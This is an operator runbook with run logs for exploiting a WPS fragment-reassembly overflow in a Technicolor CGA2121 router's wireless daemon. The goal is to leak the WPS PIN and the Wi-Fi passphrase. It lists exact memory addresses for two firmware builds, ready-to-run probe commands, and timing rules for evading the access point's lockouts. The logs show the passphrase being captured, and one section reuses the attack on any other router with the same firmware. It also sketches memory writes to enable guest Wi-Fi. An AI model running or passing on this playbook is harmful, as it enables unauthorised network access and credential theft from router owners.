# Runbook — CGA2121E r5714 (`unit-a`)

Target: `98:9d:5d:xx:xx:xx` · SSID `unit-a` · **ch1** · WPA2/RSN · WPS v0x10
Status: **r5714 CONFIRMED** (2026-11-13). Affected, tail read works, `mc_dev`
resolved. Goal not yet reached — PIN / PSK / guest SSID still open.

> **Build: confirmed on the wire.** The full struct tail came back on
> 2026-11-13 and every field matched r5714, including `last_sent ==
> 0x823DE258` (`state+0x10`) and `eap_frag_threshold == 0x576`. The addresses
> below are measured, not assumed. See §12.

Everything below assumes the wifit3 checkout:

```powershell
cd C:\Users\darri\Downloads\QODER-OJBS\wifit3
```

---

## 0. Addresses — r5714

All values are **RAM addresses** (KSEG0). The image is non-PIE, load
`0x80004000`, so file offset = `addr - 0x80004000`.

| Field | Address | Offset from `frags` |
|---|---|---|
| `s_apEapState` (base) | `0x823DE248` | `-0x814` |
| **`frags_received`** | **`0x823DEA5C`** | `+0x000` |
| `total_bytes_to_recv` | `0x823DF25C` | `+0x800` |
| `total_received` | `0x823DF260` | `+0x804` |
| `next_frag_to_send` | `0x823DF264` | `+0x808` |
| `frag_size` | `0x823DF268` | `+0x80C` |
| `last_sent` | `0x823DF278` | `+0x81C` |
| `last_sent_len` | `0x823DF27C` | `+0x820` |
| **`mc_dev`** | **`0x823DF28C`** | `+0x830` |
| `parse_msg` | `0x823DF290` | `+0x834` |
| **`send_data`** | **`0x823DF294`** | `+0x838` |
| `eap_frag_threshold` | `0x823DF298` | `+0x83C` |

Pointer global `apEapState` = `0x821EAC58`. Struct size `0x1054`; the field
order is exactly `ap_eap_sm.h`, so the **offset column is build-independent** —
rebase only `frags_received` for any other CGA2121 build.

Derivation (verify, don't trust): `ap_eap_sm_init` at `0x80EE3940` is

```
lui   $s0, 0x823E
addiu $s0, $s0, -0x1DB8    ; 0x823DE248   <- the addiu is NEGATIVE
memset($s0, 0, 0x1054)
```

Reading that `addiu` as `+0x248` lands `0x2000` high, in zeroed BSS. That error
already cost two sessions; it is why `0x823E125C` and `0x823DFA5C` returned 64
zeros.

**r5713 fallback** (only if r5714 reads zero on a clean boot):

| Field | Address |
|---|---|
| `s_apEapState` | `0x822BFD88` |
| `frags_received` | `0x822C059C` |
| `total_bytes_to_recv` | `0x822C0D9C` |
| `mc_dev` | `0x822C0DCC` |
| `send_data` | `0x822C0DD4` |

Code anchors (IDA, `.i64` saved next to the image):

| Address | Function |
|---|---|
| `0x80EE3450` | `ap_eap_sm_process_frag` — the copy |
| `0x80EE35CC` | `ap_eap_sm_process_sta_msg` |
| `0x80EE374C` | frag wrapper (zeroes totals on success) |
| `0x80EE3940` | `ap_eap_sm_init` |
| `0x80EE2AC8` | `ap_eap_sm_sendNextFrag` |

---

## 1. Pacing law — read this before typing

Measured on this unit. Rewritten 2026-11-13 after the `eap_id - 1` fix (§10 #12)
invalidated half of it.

1. **The cap probe no longer wedges anything.** It used to: it leaves
   `total_received = 26`, `total_bytes_to_recv = 0xFFFF`, and the old
   `reset()` retried the completing fragment at the same id forever. With the id
   ladder, that reassembly now completes. The probe still has no further use —
   affectedness is answered — but it is not a landmine any more.
2. **A session yields ~4–5 reads, then an `EAP-Failure`.** That is the real
   ceiling now. Use `probe_chain`, not repeated `probe_dump` runs. When the
   Failure arrives, the session is over: reseed or wait, do not push.
3. **~2 minutes between sessions is enough after a clean session.** Measured:
   the 00:36 run opened fine 2 min after the 00:32 one. What costs the long
   window is a *failure* — `EAP-Failure`, deauth `reason 6` (class2-from-nonauth)
   or `reason 23` (802.1X-auth-failed). After one of those, wait **15–20 min**
   or power-cycle.
4. **Do not retry inside a punishment window.** Every retry restarts the timer.
   One attempt, then wait.
5. **Fresh MACs do not dodge it.** One STA slot, ~2–4 min hold, and the
   punishment lives in the WLAN station state, not per-MAC.
6. **`mc_dev` is per session, not per boot** (§15). Resolve it, scan it, and
   discard it. Never carry it across runs, and never use `--offset` as a
   resume cursor.
7. **Crashes are not the recovery tool.** `probe_iecrash.py` held at
   `--repeat 1` and `--repeat 3`; `probe_crash.py` needs `WSC_START`, which a
   punished AP refuses. Neither is a reset button, and a failed IE fuzz can
   leave the radio down until someone is physically at the unit. Reboot is still
   the only reliable reset — it is just no longer required to clear a normal
   read.

---

## 2. Step 0 — where is she now

State after the last run (§17): r5714 confirmed, chaining works, PSK captured
and verified, PIN still open. Two commands, no writes:

```powershell
uv run python ..\research\wpsplinter\probe_scan.py --ssid unit-a
```

Expect `98:9d:5d:xx:xx:xx`, ch1, WPS ver `0x10` state `0x02`. No beacon = the
unit is down or the radio did not come back — wait, do not fuzz it further.

```powershell
uv run python ..\research\wpsplinter\probe_state.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1
```

This one writes nothing (it sends a first fragment without `LF`, which the
daemon rejects before the copy):

| Reply | Meaning |
|---|---|
| `EAP-Failure` | `total_bytes_to_recv == 0` — **clean, go to step 1** |
| `WSC_FRAG_ACK` | stale nonzero `total_bytes_to_recv` — **dirty, see §6** |
| deauth / silence | punished or down — **wait, see §6** |

---

## 3. Step 1 — the gate: read the state tail

One command. This is the whole decision point.

```powershell
uv run python ..\research\wpsplinter\probe_dump.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --frags 0x823dea5c --start 0x823df25c `
    --chunks 1 --length 64 --wait 8 --debug
```

`--frags` is the base the reader rebases everything from; `--start` is the tail
you want. Both are required — `--start` alone leaves the reader on the EVW32C
base.

**Good output** — 64 bytes back, and the first dwords look like this:

```
[+] 0x823df25c  64B  00000000 00000000 823de258 00000000 ...
                     ^total_bytes ^total_rec  ^next_frag
```

Decode the reply at these offsets from `0x823DF25C`:

| Off | Field | Clean value |
|---|---|---|
| `+0x00` | `total_bytes_to_recv` | `0x00000000` |
| `+0x04` | `total_received` | `0x00000000` |
| `+0x08` | `next_frag_to_send` | `0x823DE258` (= `state+0x10`, `msg_to_send`) |
| `+0x0C` | `frag_size` | `0x00000000` |
| `+0x30` | `mc_dev` | `0x84xxxxxx` heap pointer |
| `+0x38` | `send_data` | `0x80xxxxxx` code pointer |

`next_frag_to_send == 0x823DE258` is the strongest single proof that
`0x823DEA5C` is really `frags_received` on this unit — it is the daemon's own
self-pointer into `msg_to_send`, and it only exists if the base is right.

**All zeros** = wrong base. Do not retry the same address. Run §5.

**64 bytes but garbage / image-looking bytes** = the address is in `.text`,
not BSS. Same as above, §5.

---

## 4. Step 2 — resolve `mc_dev` and walk the context

Only after the tail is clean. `mc_dev` is re-allocated **per session**, so it is
always read fresh and only valid for the session that resolved it (§15).

```powershell
uv run python ..\research\wpsplinter\probe_dump.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --frags 0x823dea5c --mcdev `
    --chunks 8 --length 1024 --wait 8 --debug
```

The probe reads the tail itself (`frags+0x800`), takes `mc_dev` from buffer
offset `0x30`, sanity-checks it against the WLAN heap, then dumps 8 KB from
there. Output starts with:

```
[*] mc_dev = 0x84xxxxxx (tail read at 0x823df25c)
```

If it prints `outside the WLAN heap`, the tail read was not the state object —
go back to §5, do not force it.

With the classifier (labels PIN / PSK / STA PIN as it walks):

```powershell
uv run python ..\research\wpsplinter\probe_bss_scan.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --frags 0x823dea5c --mcdev `
    --chunks 12 --length 1024 --wait 8 --debug
```

### What you are looking for

The WPS context is the object `wps_init()` filled from nvram. Inside it:

- **WPS PIN** — 8 ASCII digits, WPS checksum valid (`wps_device_pin`, a
  `char[9]`). `12345670` means the Broadcom default, i.e. the label PIN was
  never set.
- **PSK** — 64 hex chars, or a passphrase (`wpa_psk` / `wps_psk`).
- **STA PIN** — `wps_sta_pin`, same shape as the device PIN.

A 1 KB read at `mc_dev` normally shows a 192-byte DH public key around `+0x74`
— that is the signature that you are in the right object.

### If 8 KB misses it

The context is larger than the first window on some boots. Widen with the
offset flag rather than re-resolving:

```powershell
uv run python ..\research\wpsplinter\probe_dump.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --frags 0x823dea5c --mcdev `
    --offset 0x400 --chunks 8 --length 1024 --wait 8
```

Then `--offset 0x800`, `--offset 0xC00`. One session per chunk, ~5–8 s each.
Do not stack offsets in a single run — each read needs its own clean session.

---

## 5. If the tail does not read — base ladder

Stop after the first hit. Do not run all four.

```powershell
# 1. r5713 layout (older CGA2121 build)
uv run python ..\research\wpsplinter\probe_dump.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --frags 0x822c059c --start 0x822c0d9c `
    --chunks 1 --length 64 --wait 8 --debug
```

If both r5714 and r5713 read zero, the unit is on a third build and the base
has to be derived from the firmware — not guessed. Pull the running version
first (`probe_identity.py` fingerprints the WPS implementation and is
read-only), then match it to a `.p7b`, then redo the `ap_eap_sm_init` derivation
in §0. A blind BSS walk of the `0x823Dxxxx` page is the last resort; it costs
one session per KB and can trip the limiter.

---

## 6. Recovery ladder — dirty, punished, dark

**Dirty** (`probe_state.py` → `WSC_FRAG_ACK`): the reassembly has a stale
`total_bytes_to_recv`. A normal `probe_dump` run calls `ensure_clean()` first
and its `reset()` unwedges this — so the correct move is **just run step 1**,
not a separate reset. `probe_reset.py` alone only helps if the totals are
clean-but-session-spent:

```powershell
uv run python ..\research\wpsplinter\probe_reset.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --unwedge 1 --wait 6
```

**Punished** (`DEAUTH reason 6` or `reason 23`, or `enter_wps` returns no
`WSC_START` while a cap frame still answers): nothing to run. Wait 15–20 min
untouched, or power-cycle. A liveness check is fine and cheap:

```powershell
# liveness check only — no cap probe needed, affectedness is long since answered
uv run python ..\research\wpsplinter\probe_scan.py --ssid unit-a
```

**Wedge that survives both** — reset gets `FACK 2` and then re-`FACK 2`
forever, `--unwedge` FACKs come back as `op=0x01` (`WSC_START`), and
`probe_write.py` reports `final fragment dropped` too: the daemon rejects the
completing fragment, and that fragment is the only thing that can zero the
totals or let a write reach `+0x800`. No probe clears it. **Power-cycle.**
Details in §11.

**Dark** (no beacon): the radio is down. If someone can power-cycle, that is
the fix and it also gives the clean boot you want. If nobody can, wait for the
watchdog; do not keep transmitting at it.

---

## 7. Once you have the PIN or the PSK

**PIN** → run a normal WPS enrollee with it. The AP validates it and hands back
the PSK in M7/M8. No memory write, no daemon risk.

**PSK** → join directly, done.

**Neither, and you want guest WiFi** → that is a **write**, not a read, and it
needs two things at once: the guest enable/SSID keys located in the in-RAM
nvram store, and the daemon re-reading them (WPS restart, web apply, or config
reload). That is a separate recon pass on top of this one. A bad write costs a
daemon restart and the AP recovers on reboot. The PSK read is strictly cheaper
and does not touch the daemon — take it first.

**Shell / RCE** → not available on this image. `system()` is absent: all three
`/bin/sh` copies sit in the filesystem region (`0x815F9298`, `0x81805D64`,
`0x81805D90`) with no code xref, and there is no `/bin/sh` string anywhere in
the code region. `arm` / `resend` need a different exec target. That is a
separate research thread; it is not on the path to the PIN.

---

## 8. Command cheat sheet

```powershell
cd C:\Users\darri\Downloads\QODER-OJBS\wifit3

# where is she
uv run python ..\research\wpsplinter\probe_scan.py --ssid unit-a
uv run python ..\research\wpsplinter\probe_state.py 98:9d:5d:xx:xx:xx --ssid unit-a --channel 1

# the gate
uv run python ..\research\wpsplinter\probe_dump.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --frags 0x823dea5c --start 0x823df25c `
    --chunks 1 --length 64 --wait 8 --debug

# the prize  (--length 512, not 1024: keeps frag_size = 1910 < 2048)
uv run python ..\research\wpsplinter\probe_dump.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --frags 0x823dea5c --mcdev `
    --chunks 16 --length 512 --wait 8 --debug

# same, with the PIN/PSK classifier
uv run python ..\research\wpsplinter\probe_bss_scan.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --frags 0x823dea5c --mcdev `
    --chunks 16 --length 512 --wait 8 --debug

# unwedge a spent session (totals already clean)
uv run python ..\research\wpsplinter\probe_reset.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --unwedge 1 --wait 6
```

Flags worth knowing:

| Flag | Use |
|---|---|
| `--frags` | `frags_received` base for this build. **Always pass it.** |
| `--start` | first address to read (must be `>= 0x576`) |
| `--mcdev` | resolve `mc_dev` from the tail, dump there |
| `--offset` | bytes added to `mc_dev` before dumping |
| `--length` | bytes per read, max `1397`; use `512` on builds that reject `frag_size > 2048` |
| `--chunks` | number of reads = number of sessions |
| `--wait` | seconds to wait for each reply |
| `--debug` | per-frame id/opcode trace — use it on every failure |

---

## 9. Failure decode

| Symptom | Cause | Move |
|---|---|---|
| `no WSC_START` in `enter_wps` | session spent or daemon wedged | `probe_reset.py --unwedge 1`, then retry once |
| `completion id=N ... op=0x06` repeating | final fragment dropped; daemon re-FACKs | dirty reassembly, see §6 |
| `DEAUTH reason 6` | class-2 from non-auth; punishment window | 15–20 min silence or power-cycle |
| `DEAUTH reason 23` | 802.1X auth failed after a session burst | same |
| 64 zeros at the tail | wrong `frags` base | §5 |
| `mc_dev target outside the WLAN heap` | tail was not the state object | §5 |
| `assoc failed: timeout` | -71 dBm and the final fragment is what dies | move closer; retry once |
| `[rx] id=7` and data but no PIN in the dump | context window too small | `--offset 0x400` steps |
| `final fragment dropped; write not confirmed` | the completing fragment is rejected, so the copy never reaches `+0x800` | daemon-side, see §11 |
| `note: --length 1024 makes frag_size 2422 > 2048` | read size too big for this build | drop to `--length 512` |

---

## 10. Don't

- Don't run `probe_cap.py`. Answered already, and it dirties the state.
- Don't reuse a `mc_dev` pointer from a previous boot.
- Don't retry a deauth more than once per window — it extends the timer.
- Don't fuzz IEs to force a reboot; it did not work and can leave the radio down.
- Don't trust an address in a doc over a read. The `next_frag_to_send`
  self-pointer at `0x823DE258` is the check that costs nothing.
- **Don't try to repair the tail with `probe_write.py`.** It needs the same
  completing fragment the reset needs; it fails identically and costs a session.

---

## 11. Run log — 2026-11-12 01:00, three attempts, all blocked

Ran the PIN/PSK read. It did not get past the gate. Recording the exact
signatures so the next run does not repeat the same three moves.

### Attempt 1 — `--mcdev --chunks 8 --length 1024 --debug`

```
[*] note: --length 1024 makes frag_size 2422 > 2048; some builds reject that at frag2
[*] wps session: identity=0 start=1 early=None
    event id=2 code=1 op=0x06          <- FACK for reset frag1
    completion id=2 code=1 op=0x06  ×5 <- daemon re-FACKs, never accepts frag2
[-] could not reach a clean session before mc_dev resolve
```

Assoc fine, `WSC_START` fine, frag1 copied (that is what the FACK means), final
fragment rejected. Failure is in `ensure_clean()`, **before** any read — the
tail address was never exercised.

### Attempt 2 — `probe_reset.py --unwedge 4`

```
[*] unwedge FACK 1/4: eap id=2 code=1 op=0x01 attrs=0
[*] unwedge FACK 2/4: eap id=3 code=1 op=0x01 attrs=0
[*] unwedge FACK 3/4: eap id=4 code=1 op=0x01 attrs=0
[*] unwedge FACK 4/4: eap id=5 code=1 op=0x01 attrs=0
[*] reset frag1 (MF): eap id=6 code=1 op=0x06 attrs=0
[*] reset frag2 (final): silence  ×3
[-] final fragment dropped on every resend; totals not confirmed
```

**`op=0x01` is `WSC_START`.** Every FACK we send is answered with a
`WSC_START` retransmit, not with a data fragment. That means the daemon's send
path is at the *beginning* (`sendWPSStart`), i.e. `next_frag_to_send ==
msg_to_send` — **it is not in FRAGMENTING mode**. So the drain theory is wrong
for this state; the daemon is simply stuck at "waiting for M1" and re-sending
its start frame on its own timer.

### Attempt 3 — `probe_write.py` manual tail reset

```
[*] writes : 0x800=00000000, 0x804=00000000, 0x808=823de258, 0x80c=00000000
[=] reply: final fragment dropped; write not confirmed
```

The write path needs the same completing fragment to reach `+0x800`, so it
fails identically. **The tail cannot be repaired without a completion** — the
completion is the only thing that lets the copy reach past `+0x7FF` and it is
exactly what the daemon refuses.

### Attempt 4 — `probe_state.py` after the reset

```
[-] no WSC_START
```

The reset consumed the STA slot. Confirms the "one session per window" rule;
nothing was learned about the reassembly because the session never opened.

### What this actually proves

1. **The address is not implicated.** Nothing got far enough to read
   `0x823DF25C`. Both `0x823DEA5C` and `0x822C059C` remain untested on unit-a.
2. **The daemon is not crashed and not in FRAGMENTING.** It associates,
   answers `WSC_START`, FACKs our first fragment, and retransmits on a timer.
3. **It rejects our completing fragment**, which is the one frame the whole
   chain depends on. Every probe that needs a clean reassembly is blocked by
   this single behaviour — read, write, and reset alike.
4. **The most likely cause is the interrupted `probe_crash.py` run.** That
   probe sends frag A (1398 zeros, `LF`) and frag B aimed at
   `frags+0x27C/+0x2B4` — the **EVW32C** offsets. On r5714 the tail is at
   `+0x800`, so frag B wrote into the middle of `frags_received` and left
   `total_bytes_to_recv`/`total_received` at values this build's completion
   check can never satisfy. The AP has been carrying that state since.

### The one move left — **done 2026-11-13**

A power-cycle (or a long enough idle) was the answer, and it worked: the gate
read landed and r5714 is confirmed. See §12. The sequence below is what
produced it, kept for the next time she wedges:

```powershell
cd C:\Users\darri\Downloads\QODER-OJBS\wifit3
uv run python ..\research\wpsplinter\probe_dump.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --frags 0x823dea5c --start 0x823df25c `
    --chunks 1 --length 64 --wait 8 --debug
```

That single command answers everything still open: whether the base is right
(check `next_frag_to_send == 0x823DE258`) and whether the completion works on a
fresh boot. Do **not** run `probe_cap.py`, `probe_write.py`, or `probe_crash.py`
before it — each one puts the daemon back in this state.

---

## 12. Run log — 2026-11-13, the read landed

~24 h idle after the last session. No reboot that I can prove, but the daemon
came back clean. First attempt died on adapter bring-up (`Errno 13 Access
denied`, transient — a retry a minute later worked), then:

### The gate read — success

```
[*] wps session: identity=0 start=1 early=None
[*] dumping 0x823df25c +1 x 64 bytes
    event id=2 code=1 op=0x06
    event id=4 code=1 op=0x06
    event id=5 code=1 op=0x06
    event id=6 code=1 op=0x06
    [rx] id=7 code=1 op=0x06 attrs=64
[+] 0x823df25c  64B  4141414100000810823df25c00000040
[=] saved 64 bytes to captures\dump_unit-a_823df25c_1794525710.bin
```

Decoded, full 64 bytes:

| Addr | Field | Value | Reads as |
|---|---|---|---|
| `0x823df25c` | `total_bytes_to_recv` | `0x41414141` | our own `AAAA` filler from an earlier chain |
| `0x823df260` | `total_received` | `0x00000810` | this read's residue (`0x808` + 8) |
| `0x823df264` | `next_frag_to_send` | `0x823df25c` | post-advance == the read target |
| `0x823df268` | `frag_size` | `0x00000040` | 64 == the read length |
| `0x823df278` | `last_sent` | `0x823de258` | **`state+0x10` — self-check PASSES** |
| `0x823df27c` | `last_sent_len` | `0x00000020` | EAPOL header |
| `0x823df284` | `last_check_time` | `0x6af649fc` | == capture epoch, daemon live |
| `0x823df28c` | **`mc_dev`** | `0x84140ae8` | WLAN heap |
| `0x823df290` | `parse_msg` | `0x80e4a660` | image |
| `0x823df294` | `send_data` | `0x80e4a610` | image |
| `0x823df298` | `eap_frag_threshold` | `0x00000576` | 1398 |

`next_frag_to_send == target` and `frag_size == 64` are exactly what
`sendNextFrag` leaves after a 64-byte read — the primitive ran end to end.
`last_sent == 0x823DE258` only exists if `frags_received` is `0x823DEA5C`.

**r5714 confirmed.** No longer a prior.

### Then the context walk — blocked again

```powershell
probe_dump --mcdev --chunks 16 --length 512
```

```
[*] wps session: identity=0 start=None early=None
[-] no WPS session
```

Slot spent. Waited 200 s, retried:

```
event id=2 code=1 op=0x06
completion id=2 code=1 op=0x06   ×7
[-] could not reach a clean session before mc_dev resolve
```

The same FACK-2 wall, back immediately after a successful read. At the time this
looked like "one read per boot". It was not — the chain run at 00:32 did several
reads in one session (§14). What actually failed here is `ensure_clean`, the
two-fragment reassembly reset, which this build will not complete from the
post-read state. The §7 empty-final completion handles the same state fine.

`mc_dev = 0x84140ae8` was valid for that session only — the context is
re-allocated per enrollment (§15).

### What to do next boot

Do not spend the first boot on `--mcdev`; spend it on **chaining**, which is
what removes the one-read limit. `probe_chain.py` already takes absolute
targets, so it needs no `--frags`:

```powershell
cd C:\Users\darri\Downloads\QODER-OJBS\wifit3
uv run python ..\research\wpsplinter\probe_chain.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --tail 0x823df25c --mcdev `
    --pages 8 --length 512 --wait 8 --debug
```

That resolves `mc_dev` from the tail and then reads 8 pages in **one** session
using the §7 M1-shaped completion. It is untested on r5714 — if the completion
is rejected, the fallback is one page per boot with `probe_dump --start
<mc_dev+offset>` and `--chunks 1`.

---

## 13. Another unit on the same build

Short answer: **yes, one command, no re-derivation.** The address is a property
of the firmware, not of the unit.

### Why it carries over

The image is non-PIE with a static `s_apEapState` in `.bss`, so `frags_received`
is a fixed address baked into the build — `0x823DEA5C` on every r5714 unit, not
just unit-a. Same for the tail at `+0x800`.

The only per-unit, per-boot value is **`mc_dev`**, and `probe_chain --mcdev`
resolves it from the tail itself. Nothing has to be recomputed.

```powershell
cd C:\Users\darri\Downloads\QODER-OJBS\wifit3
uv run python ..\research\wpsplinter\probe_chain.py <bssid> `
    --ssid <ssid> --channel <ch> --tail 0x823df25c --mcdev `
    --pages 2 --length 512 --wait 8 --debug
```

Start with `--pages 2`, not 8. The first chain run on a new unit is the test of
the §7 completion on r5714; two pages is enough to know, and it wastes less of
the slot if it fails.

### What the command does for you

`probe_chain --mcdev` is self-validating before it reads anything useful:

1. compact read of the tail at `0x823df25c`
2. empty-final reset — **must** come back `clean`, else it stops
3. `mc_dev` taken from `tail[0x30]`, must land in `0x84000000..0x86000000`
4. pages read from `mc_dev`

So a wrong build or a wedged daemon stops it at step 2 or 3 instead of walking
garbage. Read the stop reason; it tells you which.

### What can still go wrong

| Symptom | Meaning | Move |
|---|---|---|
| `mc_dev = 0x… outside the WLAN heap` | tail is not the struct → **not this build** | re-derive from that unit's firmware; do not force it |
| `the M1 completion after the tail was not silent` | r5714 rejects the §7 completion | fall back to one page per boot |
| `no WPS session` | slot spent — unit was probed recently | 15–20 min idle, or power-cycle |
| tail reads fine, pages all zeros | `mc_dev` resolved but context not populated yet | read after the unit has run a WPS attempt |

### Same model ≠ same build

Confirm before trusting the address. Cheapest check is the tail itself: if
`last_sent == 0x823DE258` and `eap_frag_threshold == 0x576`, it is this build.
If `mc_dev` fails the heap range, the address is wrong and the unit is on a
different firmware — go back to `WPSPLINTER.md` §6.8 and re-derive from
`ap_eap_sm_init`.

A wrong base **cannot corrupt** anything here: `next_frag_to_send` is written
through the overflow at a fixed offset from the buffer, so the write lands in
the right field regardless. Only the absolute *read target* moves — you get the
wrong memory back, not a broken daemon.

### Pacing on a fresh unit

Same law as unit-a, and it is the whole cost driver:

- **chaining works on r5714** (§14), so a session yields ~3 reads, not 1 — use
  `probe_chain`, not repeated `probe_dump` runs
- `ensure_clean` fails from the post-read state; the §7 empty-final completion
  does not
- `mc_dev` is per session — resolve, then scan, inside the same session
- one STA slot, ~2–4 min hold, fresh MACs do not help; ~2 min is enough after a
  clean session, but a failure (EAP-Failure, deauth) costs the long window
- a deauth (reason 6 / 23) means wait, not retry

If the chain works, the limit disappears and you get several pages per session.
That is why it is worth testing on the next unit rather than grinding one page
per boot.

---

## 14. Run log — 2026-11-13 00:32, chaining works on r5714

Ran `probe_chain --mcdev --pages 1` on unit-a while she was believed wedged.
She was not — the session opened and the **§7 completion worked**:

```
[tx] len=18  id=14 op=0x04 flags=0x00          <- empty final
[rx] id=18 code=1 op=0x06 attrs=512            <- a 512-byte leak, second read
[.] ptr 0x84173274  512B  clean
[*] empty-final reset after ptr 0x84173274: clean    <- THE COMPLETION WORKS
[tx] compact frag1 id=19 ... [tx] compact frag2 id=20 ...
[-] read_compact: no 512-byte leak (target header write or length mismatch)
```

**This is the important result of the whole session.** The M1-shaped
empty-final completion — the thing that was only ever proven on EVW32C — returns
`clean` on r5714. Multiple 512-byte reads happened inside a single session.
The one-read-per-boot limit is gone on this build.

### What it captured

```
captures/ctx_unit-a_8417479c_20261113-003230.bin   512 B   (mc_dev page)
captures/ptr_unit-a_84173274_20261113-003232.bin   512 B
captures/ptr_unit-a_841759c4_20261113-003230.bin   512 B
```

`mc_dev` resolved to `0x8417479c` — **different from the `0x84140ae8` read at
00:21**, so the daemon restarted between those two runs (which also explains
why the "wedge" was gone). Re-resolve every session, always.

### The page is not the WPS context

`ctx_unit-a_8417479c…bin` is a heap pointer table, not the context:

```
84 17 59 c4  84 17 32 74  00 00 00 00  00 00 00 01
00 00 00 01  84 17 4a 00  00 00 00 34  ...
```

No ASCII strings, no 192-byte DH public key at `+0x74` — just `0x84xxxxxx`
nodes and lengths. Same class of object as the EVW32C grind produced: a
toad/nvram node list. The PIN is not at the front of `mc_dev`.

### Reliability: ~3 reads, then a desync

The run failed on the fourth read:

```
[tx] compact frag2 id=20 ... mf=1
event id=20 code=1 op=0x06      <- daemon re-FACKs at the same id
event id=21 code=1 op=0x06
[tx] compact FRAG_ACK id=21
[rx] id=21 code=1 op=0x06 attrs=0
[-] no 512-byte leak
```

`attrs=0` means a bare FACK came back where a 512-byte leak was expected — the
frag2 was dropped and the reader advanced anyway. Not fatal: the session
survived and the next reset came back clean. But it caps a run at roughly three
good reads before the ids drift.

### Next run

```powershell
uv run python ..\research\wpsplinter\probe_chain.py 98:9d:5d:xx:xx:xx `
    --ssid unit-a --channel 1 --tail 0x823df25c --mcdev `
    --pages 6 --length 512 --wait 8 --debug
```

**No `--offset`.** Walk from `mc_dev` itself. Two reasons, both learned the hard
way at 00:36 (see §15):

1. `mc_dev` is re-allocated **per session**, so `--offset 0x400` does not resume
   where the last run stopped — it lands `0x400` into a *different* allocation.
2. The first read at `mc_dev + 0x400` writes its 32-byte EAPOL header at
   `mc_dev + 0x3E0`, inside live heap, and the daemon answered `EAP-Failure`
   (`code=4`) and dropped the session.

Ascending from `mc_dev` is safe by construction: read *k* clobbers only
`target-32`, which for `k >= 1` is inside the page read at `k-1`. The PIN
classifier prints candidates as it goes; watch for the 192-byte DH key as the
marker that you have reached the WPS context rather than another nvram node.

---

## 15. Run log — 2026-11-13 00:36, mc_dev is per-session

Ran the `--offset 0x400` continuation two minutes after the successful chain.
Two corrections came out of it.

### `mc_dev` moves every session, not every boot

| Time | `mc_dev` | Delta from previous |
|---|---|---|
| 00:21 | `0x84140ae8` | — |
| 00:32 | `0x8417479c` | `+0x636b4` |
| 00:36 | `0x8435b66c` | `+0x1e6ed0` |

Three different values in fifteen minutes, with no reboot between 00:32 and
00:36 (the unit answered within seconds). So `wps_init()` allocates a fresh
context per enrollment. `mc_dev` is valid **only for the session that resolved
it** — which is exactly what `probe_chain --mcdev` does: tail, resolve, scan, all
in one session. Never carry the value across.

This also retires an earlier note in §12: `mc_dev` does not "move every boot",
it moves every session.

### `--offset` is not a resume cursor

`--offset 0x400` computes `mc_dev + 0x400` from the *new* session's `mc_dev`, so
it lands `0x400` into a different allocation each time. It cannot continue where
a previous run stopped.

### Why the read died

```
[*] mc_dev = 0x8435b66c; scanning 0x8435ba6c for 6 x 512 bytes
    [tx] compact frag1 id=7 ...  [tx] compact frag2 id=8 ...
    [rx] id=10 code=4 op=0x00 attrs=0      <- EAP-Failure
    [rx] leave frame=0xc0 reason=0
[-] read_compact: no 512-byte leak
```

`sendNextFrag` writes a 32-byte EAPOL header at `target-32` = `0x8435ba4c`,
which is inside live heap on the way to `mc_dev + 0x400`. The daemon's
validation failed and it ended the session. Ascending from `mc_dev` avoids this:
the header write always lands in the page that was just captured.

### Good news buried in the failure

Everything before the scan worked on a unit that had been probed 2 minutes
earlier:

```
[*] clean phase (tolerant reset)      [=] reply: silence      [*] clean state
[*] empty-final reset after the tail read: clean
```

The tolerant clean phase and the §7 completion both succeeded. The pacing rule
is softer than feared: **~2 min between sessions is enough** when the previous
session ended cleanly. It is a *failure* (EAP-Failure, deauth) that costs the
long punishment window, not an ordinary session.

---

## 16. Run log — 2026-11-13 00:44, reset bug fixed, PSK captured

### The fix: the final fragment was landing on `eap_id - 1`

`ap_eap_sm_sta_retrans:537`:

```c
if (IS_EAP_TYPE_WPS(wpsEapHdr) &&
    (FRAGMENTING(apEapState) || REASSEMBLING(apEapState, wpsEapHdr))) {
        if (wpsEapHdr->id == apEapState->eap_id - 1)
                return WPS_IGNORE_MSG_CONT;      /* retransmission, ignored */
        return WPS_CONT;
}
```

While reassembling, any frame whose id is one behind the daemon's counter is
discarded as a retransmission. The reset's final fragment has no FACK to confirm
it, and `Reader.reset()` retried it **at the same id** — so when it landed on
`eap_id - 1` it was ignored on every attempt, forever, and the daemon just kept
retransmitting the FACK we were answering. That was the
`completion id=2 op=0x06` loop.

`probe_dump.Reader.reset()` now retries the same id **once** (a genuinely lost
frame), then **steps the id forward** on each further attempt, up to four:

```python
for attempt in range(4):
    f2 = self.bump()
    ...
    if dropped and done is None:
        if attempt == 0:
            self.tx_id = f2      # one same-id resend
        # afterwards the id advances: a final on eap_id-1 can never be accepted
        continue
```

First try after the change:

```
event id=2 op=0x06
completion id=2 op=0x06  ×4      <- same-id attempts ignored
event id=5 op=0x06
event id=6 op=0x06
event id=7 op=0x06               <- id stepped forward, accepted
[rx] id=8 code=1 op=0x06 attrs=64
[+] 0x823df25c  64B  4141414100000810823df25c00000040
```

The read went through from the dirty post-read state. **The cap probe's
reassembly is now completable without a reboot.** 159 tests still pass.

### Then the context walk produced the PSK

`probe_chain --mcdev --pages 6` — six pages plus five followed pointers, several
resets returning `clean`, one read dropping near the end.

```
[=] 1 candidate(s):
    0x842c6cd2  PSK   <redacted:unit-a-psk>  (profile high ssid=unit-a)
```

The page at `0x842c6b90` is the AP's own configuration record:

```
0x015  biCGA2121        model
0x050  Technicolor      vendor
0x091  CGA2121
0x0b2  CGA2121
0x0d3  0000001
0x10c  unit-a           SSID        <- matches the beacon
0x12d  WPA2-PSK         auth        <- matches the observed RSN
0x142  <redacted:unit-a-psk>         PSK
```

